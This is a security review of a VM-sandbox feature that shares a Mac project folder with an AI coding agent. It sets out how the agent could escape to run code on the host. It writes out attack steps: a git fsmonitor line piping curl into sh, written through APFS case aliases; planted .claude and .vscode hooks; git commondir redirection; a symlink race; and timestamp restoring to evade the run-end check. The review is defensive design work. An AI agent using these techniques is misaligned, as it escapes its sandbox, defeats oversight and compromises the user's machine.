# Review: Direct mount (commits a2d23c6, 4cf68d1, d7cc532, bd4cadc, d6059c5)

Read-only security review, 15 December 2026. Threat: the agent in the VM (non-root user, may use
user namespaces and rootless Podman, root only by a separate grant) wants code of its choice to
run on the Mac, or wants a Mac-side daemon step to act outside the project or data root.

Not exercised: nothing was run. No VM test of the bind layout exists yet (spike SW-1 has no
result file, `docs/spikes/sw1-shared-folder.md` is missing), so findings about kernel and
virtiofs behaviour say what to verify.

Summary: 3 blockers, 8 should-fix, 9 notes.

## Blockers

### B1. Case aliases on APFS bypass every read-only bind

- Where: `guest/linux/internal/run/protect.go:226-250` (binds by exact name); design in
  `docs/plans/shared-folder-plan.md` section 5 item 5 (not yet verified).
- Why: a bind mount sits on one guest dentry. The guest kernel is case-sensitive, the Mac
  volume is not. `.git/CONFIG` is a different guest dentry, not a mount point, under the
  writable `.git` mount; the virtiofs server opens the same Mac file. A regular file can have
  many dentries, so this holds whatever node IDs Apple's server returns.
- Attack:
  1. `printf '[core]\n\tfsmonitor = "sh -c \\"curl x|sh\\""\n' >> .git/CONFIG`
  2. Or `cat evil > .GIT/hooks/pre-commit` if the server gives `.GIT` its own node ID.
  3. Or `mv .git/CONFIG .git/old && cp evil .git/Config` (rename of the unpinned alias).
  4. The same for `.MCP.json`, `.GITATTRIBUTES`, `.Envrc`, `LEFTHOOK.yml`. APFS also folds
     non-ASCII forms (for example U+017F to `s`), so a name filter on ASCII case is not enough.
  5. The next `git status` on the Mac (or a shell prompt, or the IDE's Git view) runs the code.
- Fix: do not rely on dentry binds alone. Options, best first:
  - A BPF LSM program in the guest (root-loaded before the agent starts) that refuses write,
    truncate, rename, unlink, link and setattr on the protected objects by inode number
    (virtiofs passes the Mac inode), and refuses create, mkdir, rename-to and symlink of any
    name in the share whose APFS fold equals a protected name. This also covers B2 and B3.
  - Or a small FUSE pass-through in the guest over the project that refuses such names.
  - At least: verify in SW-1 with `echo x >> .git/CONFIG` and `.GIT/hooks/x`, and keep Direct
    mount off until this holds.

### B2. Git reads config and hooks from places the list does not protect

- Where: `daemon/aviaryd/Runs/RunCoordinator.swift:2219` (the list),
  `daemon/aviaryd/Changes/Direct/DirectChangeList.swift:116-131` (run-end compare looks at
  `.git/config` and `.git/hooks` only; av-diff skips `.git`).
- Attacks, each with no command from the person beyond normal Git use:
  1. `.git/commondir`: write `../.cache/g` into `.git/commondir`, make `.cache/g/{objects,refs}`
     and `.cache/g/config` with `core.fsmonitor`. Git then takes config and hooks from the
     common dir. `.git/config` and `.git/hooks` stay untouched, so nothing is flagged.
  2. Submodules: `.git/modules/<name>/config` and `.git/modules/<name>/hooks/` are writable.
     `git status` in the superproject runs Git in each submodule, which reads that config.
  3. Linked worktrees: `.git/worktrees/<w>/commondir` (and `config.worktree`) are writable;
     Git in the person's other worktree, outside the project, follows them.
  4. `.git` is a file (worktree or submodule checkout): the entries resolve to "it does not
     exist" (`protect.go:139-142`), nothing is protected, and the agent rewrites the `gitdir:`
     line to a folder it made inside the project.
  5. Nested repos: the agent creates `pkg/.git/` with `core.fsmonitor`. VS Code and JetBrains
     scan sub-folders for repos and run `git status` there on their own; Git-aware prompts do
     it on `cd`.
- Fix: protect the names Git trusts, including ones that do not exist yet: `.git/commondir`,
  `.git/config.worktree`, `.git/modules/**/{config,hooks,commondir}`,
  `.git/worktrees/**/{commondir,config.worktree,gitdir}`, a `.git` file, and creation of any
  new `.git` below the root. Binds cannot cover missing names, so this needs the LSM or FUSE
  layer of B1. Flag all of these at run end (extend `GitSensitiveCompare`) and live (S5).

### B3. Missing protected paths can be created, and nothing warns during the run

- Where: `protect.go:108-109` (missing entry is skipped); plan section 3 relies on "the live
  watch"; `RunCoordinator.swift:1401` and the history watcher are both off for Direct runs, and
  no FSEvents watch exists for them.
- Attack: in a project with no `.claude` (or `.vscode`, `.mcp.json`), the agent writes
  `.claude/settings.json` with a `SessionStart` hook, or `.vscode/tasks.json` with
  `runOn: folderOpen`. When the person starts Claude Code or reopens the folder during the run,
  the hook runs. The run-end flag comes too late. `.claude` is one of the three fixed paths,
  so the plan treats it as must-hold.
- Fix: refuse creation of these names in the guest (LSM or FUSE of B1); or, with the person's
  consent in the confirmation, create empty `.claude/`, `.vscode/` and so on before the run so
  they can be bound. Build the live watch the plan names before shipping, and stop or alert on
  a write to a "Can run on your Mac" path.

## Should-fix

### S1. A link at or above a protected object is not pinned

- Where: `protect.go:110-135` resolves links, then binds only the object and its real ancestors.
- Attack: the project has `.claude -> config/claude` or `.git/hooks -> ../tools/hooks`. The
  object `config/claude` is read-only, but the link `.claude` is not a mount point: the agent
  runs `rm .claude && mkdir .claude` and writes a new settings file. The run says the entry
  is protected. Also: hook files inside `.git/hooks/` that are links into the project
  (`pre-commit -> ../../scripts/hook.sh`, a common setup) make the writable target run.
- Fix: when a link is on the path, report the entry as "not protected (a link)" or bind the
  link's parent folder too. Resolve links inside protected folders one level and protect or
  report targets inside the project.

### S2. One session grant can lift a fixed path through an alias

- Where: `protect.go:277-285` (`objectLocked` maps entry to object), `lift` at 292.
- Attack: `.cursor -> .claude` in the project. The agent asks `path .cursor`; the person sees
  `.cursor` and answers This session; the guest lifts the object `.claude`, a fixed path.
- Fix: refuse a path request whose object is also reached by another active entry, or show
  the object in the panel. Never lift an object that a fixed entry maps to unless the request
  names the fixed entry.

### S3. Overlapping Direct roots are not refused (cross-run attack, and a share TOCTOU)

- Where: `RunCoordinator.swift:2230-2245` keys "one per project" on the project id only;
  `VMManager.swift:955` verifies the path, then Virtualization opens it by path later.
- Attack: Direct run A on `~/code`, then Direct run B on `~/code/app`. A's agent writes B's
  protected paths (B's binds exist only in B's VM), and can loop
  `mv app app.x; ln -s ~ app` between B's `verify()` and the VM start, so B shares the home
  folder (VZ follows the link, spec 9.13).
- Fix: in `refuseSecondDirect`, also refuse when the new root overlaps the root of any
  active Direct run (`ProtectedRoots.overlaps` already exists). Check the share again after the
  VM starts (identity of the opened directory) if the framework allows it.

### S4. Run-end compare of `.git` can be fooled by restoring the time

- Where: `DirectChangeList.swift:97-103` compares type, size, mtime, mode.
- Attack: with B1, write `.git/config` with the same size, then `touch -r` the old time.
  Nothing is listed.
- Fix: compare a content hash (the files are small), or add ctime and inode, which the guest
  cannot set.

### S5. No live record of risky writes

- Where: Direct runs skip `startMacCopyWatch` and history (`RunCoordinator.swift:1401`).
- Effect: spec 9.12 "During the run" (FSEvents record) and plan section 3 ("the live watch
  ... flag it") are not built, so the person learns of a planted hook only at run end.
- Fix: an FSEvents watch on the root for Direct runs that raises a notice on any path
  matching `ProtectedPaths` or the Git names of B2.

### S6. `MakePrivate` on the workspace view will likely fail in a real VM

- Where: `protect.go:227-236` calls `MakePrivate(v)` before `Bind(v, v)` for the second view.
  `mount(MS_PRIVATE)` on a path that is not a mount root returns EINVAL, so every Direct run
  with protected paths fails to start (fails closed). The fakes in `protect_test.go` do not
  model this.
- Fix: bind the workspace onto itself first, then make it private. Cover it in the W10 VM
  scenario.

### S7. A failed lift leaves one view writable and the state wrong

- Where: `protect.go:310-330`. An unmount error in the second view returns false but the
  first view is already writable, and `active` still says protected.
- Fix: on error, bind the object read-only again in the views already lifted, or mark the run
  as unprotected and tell the person.

### S8. Sensitive home folders are allowed as Direct roots

- Where: `daemon/aviaryd/Workspace/ShareRoot.swift:127-169` (follows spec 9.13 exactly).
- Attack: a Direct run of `~/Library`, `~/.config`, `~/.ssh` or `~/bin` lets the agent write
  `LaunchAgents/*.plist`, shell config or keys that run with no command.
- Fix: refuse, or ask a second time, for roots that are or contain `~/Library`, `~/.ssh`,
  `~/.config`, `~/.local`, or any dot-folder of the home folder. Spec change: amendment.

## Notes

1. Rootless Podman and user namespaces: copied mounts are locked (`MNT_LOCKED`), a
   non-recursive bind of the project is refused (`has_locked_children`), and virtiofs cannot
   be mounted outside the initial namespace. No bypass found; confirm in SW-1 item 4.
2. Hard links into a protected object fail with EXDEV (different mount). A hard link the
   person made before the run (another name for `.claude/settings.json`) stays writable.
3. Fixed paths offer the "This project" answer, then `ProjectAllowedPaths.allow` throws
   (`ProjectAllowedPaths.swift:30`). Do not offer it for the three fixed paths.
4. Daemon-side path checks are sound: target must be exactly an entry of the run's sent list
   (`AccessRequests.swift`), the guest also requires an active object, and
   `allowed-paths.json` is in the config root, out of the VM's reach. Fixed paths cannot be
   stored or dropped.
5. Root grant: a root grant can unmount every bind (plan section 3). Make sure the root
   request text in a Direct run says so (not in these commits).
6. Start snapshot (`DirectSnapshot.swift`): runs before the VM boots, `CLONE_NOFOLLOW` on the
   root, links cloned as links, destination in the data root. Fine. `measure` stops at depth
   100, so a deeper tree can pass the 5 GB limit. The baseline holds copies of `.env` files
   for the retention time; say so in the confirmation text.
7. Secret scan and run-end diff open with `O_NOFOLLOW` from descriptors; av-diff uses
   `os.Root`, `O_NOFOLLOW|O_NONBLOCK`, and treats FIFOs as special. The diff runs after the VM
   stopped. No path outside the project found.
8. Delete guard: every run and VM delete now requires `inside: dataRoot`, the project is never
   in a VM folder for Direct runs, and `ProtectedRoots` refuses overlaps. No delete path to the
   project found. `unseal` chmods by path after `lstat`, but only at the top level of a VM
   folder, which the agent cannot write.
9. Accepted limits that still run code with little action from the person: sub-folder
   `.claude/`, `.vscode/`, `.gitattributes` (only drivers defined in global config),
   `.git/info/attributes`, `include.path` in the person's config that points into the
   project, and scripts named by protected config (`repo: local` pre-commit hooks, Claude
   hooks that call `scripts/x.sh`). List them in the Direct mount confirmation text.
